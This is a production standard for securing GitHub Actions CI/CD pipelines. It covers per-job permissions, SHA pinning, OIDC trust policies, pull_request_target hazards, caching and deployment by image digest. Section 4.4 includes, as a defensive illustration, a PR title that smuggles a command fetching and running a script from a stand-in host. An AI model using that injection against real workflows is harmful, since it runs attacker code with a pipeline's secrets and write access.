# ⚡ Production GitHub Actions CI/CD Pipeline Architecture

> **Standard Identifier**: `PL-GITHUB-ACTIONS-001`  
> **Status**: Active / Production Standard  
> **Version Policy**: Evergreen — action major versions and runtime versions below are illustrative; resolve current releases and pin each action to a full commit SHA at authoring time (`R-281`, `R-282`).  
> **Target Audience**: DevOps Architects, Platform Engineers, Full-Stack Developers  
> **Classification**: Level 4 Pipeline Engineering Guide  
> **Governing Rules**: **R-064**, **R-067**, **R-118**, **R-119**, **R-120**, **R-124**, **R-125**, **R-157**, **R-158**, **R-169**, **R-177**, **R-178**  

---

## 1. Executive Summary & Core Philosophy

> **Golden Rule**: *Pipelines must be fast, deterministic, secure, and reproducible. Use OIDC for cloud authentication instead of static secrets, pin third-party actions to immutable commit SHAs, grant each job the minimum token permissions, enforce concurrency controls, and cache dependency layers.*

A CI/CD pipeline holds the credentials that can change production, and it executes code from pull requests, dependencies and third-party actions. It is therefore both the gatekeeper of production stability and one of the highest-value attack targets in the organization. Two budgets govern the design:

- **Feedback time**: pull-request checks should return in minutes. Set an explicit budget (under 10 minutes for the required checks is a common starting target) and treat regressions as defects; slow pipelines push people toward batching changes and bypassing checks.
- **Blast radius**: assume any single step can be malicious (a compromised action, a poisoned dependency, attacker-controlled PR text). The question for every job is "what can this job's token and secrets do?", and the answer should be "only what this job needs".

---

## 2. Complete Enterprise CI/CD Pipeline Topology

```
                  ┌────────────────────────────────────────────────────────┐
                  │                    GIT PUSH / PULL REQUEST             │
                  └──────────────────────────┬─────────────────────────────┘
                                             │
                       ┌─────────────────────┴─────────────────────┐
                       ▼ Concurrency: Cancel In-Progress           ▼
            ┌──────────────────────┐                    ┌──────────────────────┐
            │   LINT & TYPECHECK   │                    │   SECURITY & SAST    │
            │ • Ruff / Biome / ESLint │                 │ • Gitleaks (Secrets) │
            │ • Mypy / tsc strict  │                    │ • Semgrep / Trivy    │
            └──────────┬───────────┘                    └──────────┬───────────┘
                       │                                           │
                       └─────────────────────┬─────────────────────┘
                                             │ All checks pass
                                             ▼
                                ┌───────────────────────────┐
                                │     PARALLEL UNIT TESTS   │
                                │ • Node (Vitest) / Pytest  │
                                │ • Coverage ratchet (R-094)│
                                └────────────┬──────────────┘
                                             │
                                             ▼
                                ┌───────────────────────────┐
                                │     INTEGRATION TESTS     │
                                │ • Service containers      │
                                │ • Real Postgres & Redis   │
                                └────────────┬──────────────┘
                                             │
                         ┌───────────────────┴───────────────────┐
                         ▼ Branch: main ONLY                     ▼
              ┌────────────────────────┐              ┌────────────────────────┐
              │ DOCKER BUILDX & PUSH   │              │ CLOUD DEPLOY (OIDC)    │
              │ • BuildKit GHA Cache   │              │ • Zero static secrets  │
              │ • Scan, SBOM, attest   │              │ • Environment approval │
              └────────────────────────┘              └────────────────────────┘
```

Trust boundary: everything above the "main ONLY" line may run on untrusted pull-request code and must hold no deploy credentials. Only jobs below it request an OIDC token or write to a registry.

---

## 3. Production GitHub Actions Workflow (`.github/workflows/ci.yml`)

Action references use major-version tags for readability. In a real repository replace each with the full commit SHA plus a version comment (section 4.2).

```yaml
name: Enterprise Production Pipeline

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]
  merge_group:

# Cancel redundant in-progress runs for the same branch
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}

# Deny by default; each job grants itself only what it needs.
permissions: {}

env:
  AWS_REGION: us-east-1
  ECR_REPOSITORY: api

jobs:
  lint-and-typecheck:
    name: Code Hygiene & Type Check
    runs-on: ubuntu-latest
    timeout-minutes: 10
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - uses: actions/setup-node@v4
        with:
          node-version-file: .nvmrc
          cache: npm
      - run: npm ci --ignore-scripts
      - run: npm run lint
      - run: npm run typecheck

  test-unit-integration:
    name: Unit & Integration Tests (Node ${{ matrix.node }})
    runs-on: ubuntu-latest
    timeout-minutes: 20
    permissions:
      contents: read
    strategy:
      fail-fast: false
      matrix:
        node: [20, 22]
    services:
      postgres:
        image: postgres:17
        env:
          POSTGRES_USER: app
          POSTGRES_PASSWORD: ci-only-not-a-secret
          POSTGRES_DB: app_test
        ports:
          - 5432:5432
        options: >-
          --health-cmd "pg_isready -U app -d app_test"
          --health-interval 5s
          --health-timeout 3s
          --health-retries 10
    env:
      DATABASE_URL: postgres://app:ci-only-not-a-secret@localhost:5432/app_test
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - uses: actions/setup-node@v4
        with:
          node-version: ${{ matrix.node }}
          cache: npm
      - run: npm ci --ignore-scripts
      - name: Run Tests with Coverage
        run: npm run test:ci -- --coverage
      - name: Upload coverage report
        if: always() && matrix.node == 22
        uses: actions/upload-artifact@v4
        with:
          name: coverage
          path: coverage/
          retention-days: 7

  build-and-push-docker:
    name: Multi-Stage Docker Buildx
    runs-on: ubuntu-latest
    timeout-minutes: 30
    needs: [lint-and-typecheck, test-unit-integration]
    permissions:
      contents: read
      id-token: write       # OIDC token for cloud auth and keyless attestation
      attestations: write   # store build provenance
      security-events: write
    outputs:
      digest: ${{ steps.push.outputs.digest }}
      registry: ${{ steps.ecr.outputs.registry }}
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Set up Docker Buildx
        uses: docker/setup-buildx-action@v3

      # Every event: build and load locally so the scan gates PRs too. No credentials involved.
      - name: Build image for scanning
        uses: docker/build-push-action@v6
        with:
          context: .
          load: true
          tags: api:ci
          cache-from: type=gha
          cache-to: type=gha,mode=max

      - name: Scan image (fixable High/Critical fail the job)
        uses: aquasecurity/trivy-action@0.28.0
        with:
          image-ref: api:ci
          format: sarif
          output: trivy-image.sarif
          severity: CRITICAL,HIGH
          ignore-unfixed: true
          exit-code: "1"
      - name: Upload scan results
        if: always() && github.event_name != 'pull_request'
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: trivy-image.sarif
          category: container-image

      # main only from here: authenticate to AWS ECR via OIDC (zero static IAM keys)
      - name: Configure AWS Credentials (OIDC)
        if: github.event_name == 'push'
        uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-actions-ecr-push
          aws-region: ${{ env.AWS_REGION }}
      - name: Log in to ECR
        if: github.event_name == 'push'
        id: ecr
        uses: aws-actions/amazon-ecr-login@v2

      - name: Build and Push with Cache
        if: github.event_name == 'push'
        id: push
        uses: docker/build-push-action@v6
        with:
          context: .
          push: true
          tags: ${{ steps.ecr.outputs.registry }}/${{ env.ECR_REPOSITORY }}:${{ github.sha }}
          cache-from: type=gha
          sbom: true
          provenance: mode=max

      - name: Attest build provenance
        if: github.event_name == 'push'
        uses: actions/attest-build-provenance@v2
        with:
          subject-name: ${{ steps.ecr.outputs.registry }}/${{ env.ECR_REPOSITORY }}
          subject-digest: ${{ steps.push.outputs.digest }}
          push-to-registry: true

  deploy-production:
    name: Deploy to Production
    runs-on: ubuntu-latest
    timeout-minutes: 20
    needs: [build-and-push-docker]
    if: github.event_name == 'push'
    environment:
      name: production
      url: https://api.internal.example
    concurrency:
      group: deploy-production
      cancel-in-progress: false   # never interrupt a rollout halfway
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Configure AWS Credentials (OIDC)
        uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-actions-deploy-role
          aws-region: ${{ env.AWS_REGION }}
      - name: Deploy the exact digest that was scanned and attested
        env:
          IMAGE_REPO: ${{ needs.build-and-push-docker.outputs.registry }}/${{ env.ECR_REPOSITORY }}
          IMAGE_DIGEST: ${{ needs.build-and-push-docker.outputs.digest }}
        run: |
          aws eks update-kubeconfig --name prod-cluster --region "$AWS_REGION"
          # --atomic rolls the release back if it does not become ready (Helm 3 flag name)
          helm upgrade --install api ./deploy/chart \
            --namespace api \
            --set image.repository="$IMAGE_REPO" \
            --set image.digest="$IMAGE_DIGEST" \
            --atomic --wait --timeout 10m
      - name: Post-deploy smoke test
        run: ./ci/smoke-test.sh https://api.internal.example
```

Design decisions in this workflow:
- **`permissions: {}` at the root**, then per-job grants. A workflow-level `id-token: write` would hand OIDC capability to the lint and test jobs, which execute PR code.
- **Build → scan → push → attest → deploy are tied together by digest**, passed as a job output. Deploying `:${{ github.sha }}` by tag would allow the tag to be re-pointed between scan and deploy.
- **Two roles**: the build job's role can only push to one ECR repository; the deploy role can only deploy. Neither role is assumable from pull-request runs because the trust policy pins the `sub` claim (section 4.3).
- **`persist-credentials: false`** stops `actions/checkout` from leaving the job token in `.git/config`, where later steps (including third-party actions) can read it.
- **`timeout-minutes` on every job**: the default job timeout is 6 hours, which turns a hung test into hours of billed runner time.
- **`fail-fast: false`** on the test matrix keeps all legs running so one flaky leg does not hide a real failure in another. Use `fail-fast: true` when minutes matter more than complete signal.
- **`merge_group`** runs the same checks for the merge queue; without it, required checks never report for queued merges.

---

## 4. Security Hardening & Principle of Least Privilege

1. **Top-Level Permissions**: Declare `permissions: {}` (or `contents: read`) at the workflow root and grant write scopes per job. Also set the repository/organization default for `GITHUB_TOKEN` to read-only so that workflows that forget the block fail closed.
2. **Action SHA Pinning**: Never use `@v1` or `@main` for third-party actions; pin to the full 40-character commit SHA with the version as a trailing comment.
3. **OIDC Federation**: Ban long-lived static AWS/GCP/Azure access keys in GitHub Secrets. Exchange the per-job OIDC token for short-lived cloud credentials (for AWS the role session defaults to one hour and can be shortened).

### 4.1 `GITHUB_TOKEN` Permission Map

| Job does | Minimum permissions |
| :--- | :--- |
| Checkout, build, test | `contents: read` |
| Upload SARIF to code scanning | `security-events: write` (plus `contents: read`; `actions: read` on private repos) |
| Cloud auth via OIDC | `id-token: write` |
| Push to GitHub Container Registry | `packages: write` |
| Create artifact attestations | `id-token: write`, `attestations: write` |
| Comment on / label a PR | `pull-requests: write` (and `issues: write` for issue-style comments) |
| Create a release or push a tag | `contents: write` |

Naming any permission sets all unnamed ones to `none`, so a job-level block is a complete allowlist. Pull requests from forks always receive a read-only token and no secrets on the `pull_request` event, regardless of what the workflow asks for.

### 4.2 Pinning Actions by Full SHA

A tag such as `v4` is a mutable Git ref. If the action's repository or a maintainer account is compromised, existing tags can be re-pointed at malicious code, and every workflow referencing the tag runs it on the next trigger with that job's secrets; this has happened to widely used actions. A full-length commit SHA is the only immutable reference.

```bash
# Resolve the commit a tag currently points to, then write:
#   uses: OWNER/REPO@COMMIT_SHA # TAG
ACTION_REPO="actions/checkout"
ACTION_TAG="v4"
gh api "repos/${ACTION_REPO}/commits/${ACTION_TAG}" --jq '.sha'
```

- Keep pins fresh with Dependabot (`package-ecosystem: github-actions`) or Renovate; both update the SHA and the version comment together. Stale pins are their own risk.
- Pinning is only as deep as the action: a pinned action that itself references `@main` of another action, or downloads an unpinned binary at runtime, is still mutable. Review what high-privilege actions do, and prefer actions from the platform or the vendor whose service is being called.
- Enforce it: the repository/organization Actions policy can restrict which actions may run and can require full-SHA pins. Lint workflows with `actionlint` (syntax, expressions) and a security linter such as `zizmor` (injection, excessive permissions, unpinned references).
- Docker-based steps and `container:`/`services:` images are pinned by digest for the same reason.

### 4.3 OIDC Cloud Authentication Without Static Secrets

For each job that declares `id-token: write`, GitHub can mint a signed JWT describing the run (`repository`, `ref`, `environment`, `workflow`, and a composite `sub`). The cloud provider is configured once to trust GitHub's issuer and maps claims to a role. There is no stored secret to leak or rotate.

The security of the scheme is entirely in the **trust policy conditions**. An AWS role trust policy that pins both audience and subject:

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:ORG_NAME/REPO_NAME:environment:production"
        }
      }
    }
  ]
}
```

| `sub` pattern | Who can assume the role | Use for |
| :--- | :--- | :--- |
| `repo:ORG/REPO:environment:production` | Jobs that reference the `production` environment (and so pass its protection rules) | Production deploy roles |
| `repo:ORG/REPO:ref:refs/heads/main` | Jobs running on `main` without an environment | Registry push from main |
| `repo:ORG/REPO:pull_request` | Any `pull_request` run in the repo | Read-only preview/plan roles only |
| `repo:ORG/REPO:*` (wildcard, `StringLike`) | Any branch, tag, or PR run in the repo | Avoid: a feature branch can then assume the role |
| `repo:ORG/*` | Any repo in the org | Never for anything with write access |

When a job references an environment, the `sub` claim uses the environment form instead of the ref form; a trust policy written for one will not match the other. The same model applies to other clouds: GCP Workload Identity Federation (`google-github-actions/auth` with a workload identity provider and attribute conditions) and Azure federated credentials (`azure/login` with client, tenant and subscription IDs, no client secret). In every case, restrict by repository **and** by ref or environment, and give the federated role only the permissions of that one job.

### 4.4 Script Injection and Safe Patterns

`${{ }}` expressions are substituted into the script text **before** the shell runs. Any attacker-controlled value interpolated into `run:` is therefore code. Attacker-controlled contexts include PR and issue titles and bodies, comment bodies, branch names (`github.head_ref`), commit messages, and author names.

```yaml
# VULNERABLE: a PR titled  a"; curl https://evil.invalid/x | sh; echo "  executes in the job
# - run: echo "Title: ${{ github.event.pull_request.title }}"

# SAFE: pass untrusted values through the environment and quote the variable
name: pr-title-check
on:
  pull_request:
    types: [opened, edited, synchronize]
permissions: {}
jobs:
  check-title:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - name: Enforce Conventional Commit title
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          if ! printf '%s' "$PR_TITLE" | grep -Eq '^(feat|fix|docs|refactor|test|chore|perf|ci)(\([a-z0-9-]+\))?!?: .+'; then
            echo "::error::PR title must follow Conventional Commits"
            exit 1
          fi
```

The same rule applies to `actions/github-script` (read values from `context`/`process.env`, never interpolate `${{ }}` into the script body) and to values written to `$GITHUB_ENV` or `$GITHUB_OUTPUT` (a newline in untrusted input can define additional variables; validate first). Treat PR text that reaches an AI agent step as untrusted data as well (R-178).

### 4.5 `pull_request_target` and `workflow_run` Hazards

| Trigger | Workflow file comes from | Token / secrets | Safe use |
| :--- | :--- | :--- | :--- |
| `pull_request` | The PR's merge commit | Read-only token and no secrets for forks | Build and test untrusted code |
| `pull_request_target` | The **base** branch | Read/write token and secrets available | Labeling, triage, commenting using only event metadata |
| `workflow_run` | The default branch | Read/write token and secrets available | Privileged follow-up (comment, upload) after an untrusted run |

The exploit ("pwn request") is the combination: a `pull_request_target` workflow that **checks out the PR head** (`ref: ${{ github.event.pull_request.head.sha }}`) and then runs anything from it — `npm install` (lifecycle scripts), `make`, a test runner, a local action, even a linter that loads config or plugins from the repo. The attacker's code then runs with the base repository's secrets and write token.

Safe patterns:
- Use `pull_request` for anything that executes PR code. Accept that fork PRs get no secrets; design tests so they do not need any.
- Use `pull_request_target` only for jobs that never check out or execute PR content. If PR files must be read, check them out into a separate directory with `persist-credentials: false` and treat them strictly as data.
- For "run tests, then comment results on a fork PR": an unprivileged `pull_request` workflow uploads results as an artifact; a separate `workflow_run` workflow downloads it and comments. The artifact is attacker-controlled input: validate it (expected filenames, sizes, numeric PR number), never execute it, and never extract it over the workspace.
- Require approval before workflows run for first-time or all outside contributors (repository Actions settings).
- Caches can cross trust levels: a cache saved by a default-branch run is restorable by later runs on other branches. Do not restore general-purpose caches in release jobs that publish artifacts, or key them so that only the trusted workflow can write them.

### 4.6 Environments and Approvals

Environments are the control point between "CI passed" and "production changed":
- **Required reviewers** pause the job until an authorized person approves; enable "prevent self-review" so the person who triggered the run cannot approve it.
- **Deployment branch/tag rules** restrict which refs may deploy to the environment (for example only `main` or `v*` tags).
- **Environment secrets and variables** are released to a job only after its protection rules pass, so production credentials are unreachable from other jobs.
- **Wait timers** add a fixed delay, useful as a soak period between staging and production.
- The environment name appears in the OIDC `sub` claim (4.3), so cloud-side trust can require that the environment's rules were satisfied.

Environment protection is bypassable by anyone who can edit the environment settings (repository admins), so keep the admin set small and review the audit log.

### 4.7 Artifact Attestations (Build Provenance)

An attestation is a signed statement binding an artifact digest to the workflow, commit and runner that produced it. It lets a deploy step or admission controller answer "was this exact digest built by our release workflow from our repository?" The build job in section 3 creates one; verify before deploying:

```bash
IMAGE_DIGEST_REF="123456789012.dkr.ecr.us-east-1.amazonaws.com/api@sha256:REPLACE_WITH_DIGEST"

gh attestation verify "oci://${IMAGE_DIGEST_REF}" \
  --repo ORG_NAME/REPO_NAME \
  --signer-workflow ORG_NAME/REPO_NAME/.github/workflows/ci.yml
```

Provenance proves where an artifact came from, not that the source was safe; it complements scanning rather than replacing it (R-125, R-280). Verification only has value when something enforces it (a deploy gate or a cluster admission policy). Signing with Cosign and SBOM generation are covered in [docker-containers.md](../sections/devops-infrastructure/docker-containers.md).

### 4.8 Self-Hosted Runner Risks

| Risk | Mechanism | Mitigation |
| :--- | :--- | :--- |
| Persistence between jobs | A long-lived runner keeps its filesystem, Docker cache and processes; one job can plant a backdoor for the next | Ephemeral runners: one job per fresh VM/pod (`--ephemeral` registration or an autoscaling controller such as Actions Runner Controller) |
| Untrusted code on your network | A fork PR's workflow runs on a machine inside the corporate network | Never attach self-hosted runners to public repositories; for private repos restrict with runner groups to specific repositories/workflows |
| Lateral movement | Runner has an instance profile or reachable internal services | No ambient cloud credentials on the runner; egress allowlist; isolated subnet |
| Docker socket exposure | Jobs with access to the host Docker daemon are root on the host | Rootless or VM-isolated builds; do not share the host daemon across jobs |
| Patch drift | You own the OS, toolchain and runner agent updates | Rebuild runner images on a schedule from a pinned, scanned base |

Choose self-hosted runners for a concrete reason (private network access, specialized hardware, large caches, cost at high volume), not by default; hosted runners give a fresh VM per job with no maintenance.

---

## 5. Reusable Workflows and Composite Actions

| Mechanism | Unit of reuse | Has its own jobs/runners | Can use secrets/environments | Choose when |
| :--- | :--- | :--- | :--- | :--- |
| **Reusable workflow** (`on: workflow_call`) | Whole jobs | Yes | Yes (passed explicitly or `secrets: inherit`) | Standardizing an entire pipeline stage (build-scan-push, deploy) across repositories |
| **Composite action** (`runs.using: composite`) | A sequence of steps inside a caller's job | No (runs in the caller's job) | Only what the caller passes as inputs/env | Removing repeated setup steps (toolchain + cache + install) |
| **JavaScript/Docker action** | One step with real logic | No | Inputs/env | Logic that needs a real language and tests |

### 5.1 Reusable deploy workflow

```yaml
# .github/workflows/deploy.yml
name: deploy
on:
  workflow_call:
    inputs:
      environment:
        description: Target environment name
        required: true
        type: string
      image-digest:
        description: Image digest (sha256:...) to deploy
        required: true
        type: string
    secrets:
      SLACK_WEBHOOK_URL:
        required: false

permissions: {}

jobs:
  deploy:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    environment: ${{ inputs.environment }}
    concurrency:
      group: deploy-${{ inputs.environment }}
      cancel-in-progress: false
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Deploy
        env:
          TARGET_ENV: ${{ inputs.environment }}
          IMAGE_DIGEST: ${{ inputs.image-digest }}
        run: ./ci/deploy.sh "$TARGET_ENV" "$IMAGE_DIGEST"
```

Caller (a job-level `uses`, not a step):

```yaml
name: release
on:
  push:
    tags: ["v*"]
permissions: {}
jobs:
  deploy-staging:
    uses: ./.github/workflows/deploy.yml
    permissions:
      contents: read
      id-token: write
    with:
      environment: staging
      image-digest: sha256:REPLACE_WITH_DIGEST
  deploy-production:
    needs: [deploy-staging]
    uses: ./.github/workflows/deploy.yml
    permissions:
      contents: read
      id-token: write
    with:
      environment: production
      image-digest: sha256:REPLACE_WITH_DIGEST
```

Rules: a called workflow can never have more token permissions than the caller grants; pass secrets by name rather than `secrets: inherit` when the called workflow lives in another repository; reference cross-repository reusable workflows by full SHA exactly like actions; keep the digest (not a tag) as the interface between build and deploy.

### 5.2 Composite action for repeated setup

```yaml
# .github/actions/setup-node-deps/action.yml
name: Setup Node and install dependencies
description: Installs the pinned Node version and lockfile-frozen dependencies with caching
inputs:
  node-version:
    description: Node.js version (defaults to .nvmrc)
    required: false
    default: ""
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v4
      with:
        node-version: ${{ inputs.node-version }}
        node-version-file: ${{ inputs.node-version == '' && '.nvmrc' || '' }}
        cache: npm
    - name: Install dependencies
      shell: bash
      run: npm ci --ignore-scripts
```

Every `run` step in a composite action must declare `shell`. Call it with `uses: ./.github/actions/setup-node-deps` after `actions/checkout`.

---

## 6. Caching

| Cache layer | Mechanism | Key on | Notes |
| :--- | :--- | :--- | :--- |
| Package manager download cache | `setup-node` / `setup-python` / `setup-go` built-in `cache:` | Lockfile hash (automatic) | Caches the download store, not `node_modules`; `npm ci` still runs but skips the network |
| Arbitrary directories | `actions/cache` | `runner.os` + tool version + `hashFiles` of lockfiles | Use `restore-keys` for a partial hit; a cache entry is immutable once saved under a key |
| Docker layers | BuildKit `cache-from/cache-to: type=gha` or `type=registry` | Layer content | `mode=max` also caches intermediate stages; registry cache is shareable beyond one repo |
| Build outputs (Turborepo/Nx/Bazel/sccache) | Remote cache service | Content hash of inputs | Largest wins in monorepos; write access to the remote cache must be limited to trusted runs |

```yaml
name: cache-example
on: [pull_request]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Cache Playwright browsers
        id: pw-cache
        uses: actions/cache@v4
        with:
          path: ~/.cache/ms-playwright
          key: playwright-${{ runner.os }}-${{ hashFiles('package-lock.json') }}
      - name: Install browsers on cache miss
        if: steps.pw-cache.outputs.cache-hit != 'true'
        run: npx playwright install --with-deps chromium
```

Cache behavior that causes surprises:
- **Scope**: a run can restore caches created on its own branch, its base branch, and the default branch — not from sibling branches. A new PR starts warm only if the default branch has saved a cache with a matching key or restore-key prefix.
- **Eviction**: repositories have a cache storage quota and entries unused for a period are evicted (check current limits in the platform documentation). Overly specific keys (including `github.sha`) create a new entry per run and evict useful ones.
- **Correctness**: never cache something the lockfile does not fully determine without including its other inputs in the key (OS, architecture, runtime version). A wrong-key hit produces failures that "pass on re-run".
- **Do not cache secrets or credentials**; caches are readable by any workflow run in scope, including PR runs.

---

## 7. Concurrency Groups

| Goal | Configuration | Why |
| :--- | :--- | :--- |
| Cancel superseded PR runs | `group: ${{ github.workflow }}-${{ github.ref }}`, `cancel-in-progress: true` for non-main | Only the latest commit's result matters |
| Never cancel main builds | Expression `cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}` | Each main commit needs a complete record and artifact |
| Serialize deployments per environment | `group: deploy-${{ inputs.environment }}`, `cancel-in-progress: false` | Two rollouts to one environment must not interleave, and a rollout must not be killed midway |
| Serialize infrastructure applies | `group: terraform-${{ inputs.workspace }}` | Avoid state-lock contention and conflicting applies |

A concurrency group holds at most one running and one pending run. When a third arrives, the older **pending** run is cancelled, so with `cancel-in-progress: false` an intermediate commit's deployment can be skipped. That is correct for "deploy latest" pipelines; if every commit must be deployed in order, use a queue outside this mechanism (for example a merge queue plus deploy-on-merge).

---

## 8. Cost and Time Optimization

1. **Measure first**: find the slowest jobs and the most-run workflows in the Actions usage/insights views; optimize by total minutes (duration × frequency), not by the single slowest run.
2. **Skip work that cannot be affected**: `paths`/`paths-ignore` filters for docs-only changes. Caveat: a required status check from a workflow that is skipped by a path filter stays pending and blocks the merge. Either keep the workflow always triggered and skip at the job/step level (a skipped job reports success), or use a small always-run "gate" job that aggregates results.
3. **Fail early, in parallel**: lint and typecheck in a separate fast job; do not chain every job with `needs` unless the later job is expensive or privileged.
4. **Shard long test suites** across a matrix (most test runners support `--shard=INDEX/TOTAL`); balance shard count against per-job startup overhead (checkout + install is paid per shard).
5. **Right-size runners**: larger runners cost more per minute but can be cheaper overall for CPU-bound builds; measure both. macOS and Windows hosted minutes are billed at a multiple of Linux minutes (check current pricing), so run only the platform-specific legs there.
6. **Shallow by default**: `actions/checkout` fetches a single commit by default; use `fetch-depth: 0` only for jobs that need history (versioning tools, secret scanning of ranges).
7. **Bound everything**: `timeout-minutes` per job, artifact `retention-days`, and concurrency cancellation.
8. **Do not retry blindly**: automatic re-runs hide flaky tests and double the cost. Quarantine and fix flaky tests instead.

---

## 9. Debugging

```bash
# Logs of only the failed steps of a run
RUN_ID="1234567890"
gh run view "$RUN_ID" --log-failed

# Re-run only failed jobs with runner and step debug logging enabled
gh run rerun "$RUN_ID" --failed --debug

# Watch a run until it finishes; non-zero exit when it fails
gh run watch "$RUN_ID" --exit-status

# Static validation before pushing
actionlint
```

- **Debug logging**: re-run with "Enable debug logging", or set the repository variable/secret `ACTIONS_STEP_DEBUG` to `true` for verbose step logs (and `ACTIONS_RUNNER_DEBUG` for runner diagnostics).
- **Job summaries**: append Markdown to `$GITHUB_STEP_SUMMARY` (test totals, deployed digest, links) so the outcome is readable without opening logs.
- **Expression problems**: print contexts through an environment variable (`env: EVENT_JSON: ${{ toJSON(github.event) }}` then `printf '%s' "$EVENT_JSON"`), never by interpolating them into the script. Secrets are masked in logs only when they appear verbatim; a transformed secret (base64, JSON-embedded) is not masked.
- **`if:` pitfalls**: a job with `needs` is skipped when a dependency is skipped or fails unless its condition uses a status function (`always()`, `!cancelled()`, `failure()`); string comparisons are case-insensitive; an `if:` that starts with `!` must be wrapped in `${{ }}` to be valid YAML.
- **Local iteration**: tools such as `act` approximate hosted runners for fast feedback, but differ in images, permissions and OIDC; treat a local pass as a hint only.
- **Interactive SSH/tmate sessions** expose the job's secrets to whoever connects; do not use them on jobs with production credentials.

---

## 10. Common Pitfalls & Anti-Patterns

| Anti-Pattern | Root Cause | Production Consequence | Remediated Standard |
| :--- | :--- | :--- | :--- |
| **Static Cloud Credentials** | Storing `AWS_ACCESS_KEY_ID` in GitHub Secrets | Key compromise leads to persistent unauthorized cloud access | Use OIDC token federation with short-lived session roles |
| **Mutable Action Tags** | Using `uses: some-org/some-action@v4` | A re-pointed tag runs attacker code with the job's secrets | Pin third-party actions to immutable 40-character commit SHAs |
| **Redundant Concurrent Builds** | Missing `concurrency` configuration | Wasted runner minutes; older deploys can finish after newer ones | Configure `concurrency` with `cancel-in-progress: true` for PR branches and serialized deploy groups |
| **Uncached Dependencies** | Re-downloading npm/pip packages on every run | Slower feedback and higher runner cost on every run | Use native setup action caching (`cache: 'npm'` or `actions/cache`) |
| **Workflow-Wide Write Token** | No `permissions` block, or `write-all` | Any compromised step can push code, alter releases, or approve PRs | `permissions: {}` at root, per-job minimal grants |
| **Wildcard OIDC Trust** | Trust policy matches `repo:ORG/REPO:*` | Any branch or PR workflow can assume the production role | Pin `sub` to an environment or protected ref |
| **Checkout of PR Head in `pull_request_target`** | Wanting secrets for fork PR tests | Fork author executes code with base-repo secrets | Split into unprivileged `pull_request` + privileged `workflow_run` |
| **Untrusted Input in `run:`** | `${{ github.event.* }}` interpolated into shell | Command injection through a PR title or branch name | Pass through `env:` and quote |
| **Deploying a Tag** | Build and deploy linked by mutable tag | Deployed image differs from the scanned one | Pass and deploy the digest |
| **Scans With `continue-on-error`** | Avoiding red builds | Findings never block; gate is decorative | Enforce exit codes; manage exceptions in a reviewed ignore file with expiry |
| **Long-Lived Self-Hosted Runner on a Public Repo** | Cost saving | Any fork PR gets code execution inside your network | Hosted runners for public repos; ephemeral isolated runners otherwise |
| **Secrets in Logs via Debug Output** | `set -x`, printing env, or transformed secrets | Credentials readable by everyone with log access | No `set -x` around secret use; never echo secrets (R-177) |

---

## 11. Verification Checklist & Production Audit

- [ ] `concurrency` block with `cancel-in-progress` prevents redundant CI runs on PR update; deploy jobs use a per-environment group with `cancel-in-progress: false`.
- [ ] OIDC is configured for cloud deployments with zero static cloud credentials stored in secrets.
- [ ] Cloud trust policies pin the OIDC `aud` and a specific `sub` (environment or protected ref); no repository-wide wildcards for write roles.
- [ ] Workflow root declares `permissions: {}` or read-only; every write scope is granted at job level with a reason.
- [ ] All third-party actions and cross-repo reusable workflows are pinned to immutable commit SHA hashes, with an update bot keeping them current.
- [ ] No `${{ }}` expression containing user-controlled data appears inside a `run:` or script body.
- [ ] No `pull_request_target` or `workflow_run` workflow checks out and executes pull-request code.
- [ ] Production deploys go through an environment with required reviewers, branch restrictions and self-review prevention.
- [ ] Build, scan, attestation and deploy reference the same image digest; attestation verification is enforced before or at deploy.
- [ ] Docker BuildKit caching (`type=gha` or registry) and dependency caching are effective (cache-hit visible in logs).
- [ ] Every job sets `timeout-minutes`; artifacts set `retention-days`.
- [ ] Required PR checks complete within the team's stated time budget, and the budget is tracked.
- [ ] Self-hosted runners, if any, are ephemeral, network-isolated, and not attached to public repositories.
- [ ] `actionlint` (and a workflow security linter) run in CI on changes under `.github/`.

<!-- devskill:eof path=pipelines/github-actions.md read-check=73e3fc -->
